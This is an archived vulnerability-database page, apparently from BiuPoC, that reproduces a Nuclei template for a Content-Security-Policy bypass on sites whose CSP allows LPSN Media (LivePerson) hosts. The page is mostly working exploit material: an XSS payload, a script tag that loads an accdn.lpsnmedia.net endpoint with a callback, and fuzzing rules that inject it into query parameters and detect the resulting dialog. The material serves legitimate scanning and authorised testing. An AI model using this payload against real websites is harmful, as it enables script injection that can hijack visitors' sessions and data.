---
title: 'lpsnmedia-accdn-csp-bypass: Content-Security-Policy Bypass - LPSN Media'
cve: ''
severity: 中危
type: ''
vendor: ''
product: LPSN Media
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/lpsnmedia-accdn-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/eEzDwdnD_TvEF5XCzLbEj0Ly5BcnT_C60-h9thmVDoRJx5-OFXZLVz4CBD_lwAAu0HlYWYlRVovmA9EqE9rr4_P4DO1-WWXFBXiBc0ZOgPWixgyNkT0ZUiQi
references:
- https://s4e.io/tools/lpsn-media-content-security-policy-bypass-scanner
- https://developers.liveperson.com/content-security-policy.html
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/renniepak/CSPBypass/blob/main/data.tsv
---

# lpsnmedia-accdn-csp-bypass: Content-Security-Policy Bypass - LPSN Media

> 数据来源：[BiuPoC](https://poc.biu.life/ti/eEzDwdnD_TvEF5XCzLbEj0Ly5BcnT_C60-h9thmVDoRJx5-OFXZLVz4CBD_lwAAu0HlYWYlRVovmA9EqE9rr4_P4DO1-WWXFBXiBc0ZOgPWixgyNkT0ZUiQi) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：LPSN Media
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: lpsnmedia-accdn-csp-bypass

info:
  name: Content-Security-Policy Bypass - LPSN Media
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,lpsnmedia-accdn,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "lpsnmedia.net"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: lpsnmedia_accdn_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://accdn.lpsnmedia.net/api/account/1/configuration/engagement-window/window-confs/1?cb=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "lpsnmedia_accdn_csp_xss == true"
# digest: 4a0a0047304502201c469cee37ea05204d6e0d01d5b43de7a761428a1bf345f65ed8145bff3252c9022100d0989c72a61523c52f38315006903e490a1d5497d6a267dd98e06253b01fcf48:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_lpsnmedia-accdn-csp-bypass-content-security-policy-bypass-lpsn-media.yaml`](../../pocs/2025/2025_lpsnmedia-accdn-csp-bypass-content-security-policy-bypass-lpsn-media.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/lpsnmedia-accdn-csp-bypass.yaml
- https://s4e.io/tools/lpsn-media-content-security-policy-bypass-scanner
- https://developers.liveperson.com/content-security-policy.html
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/renniepak/CSPBypass/blob/main/data.tsv
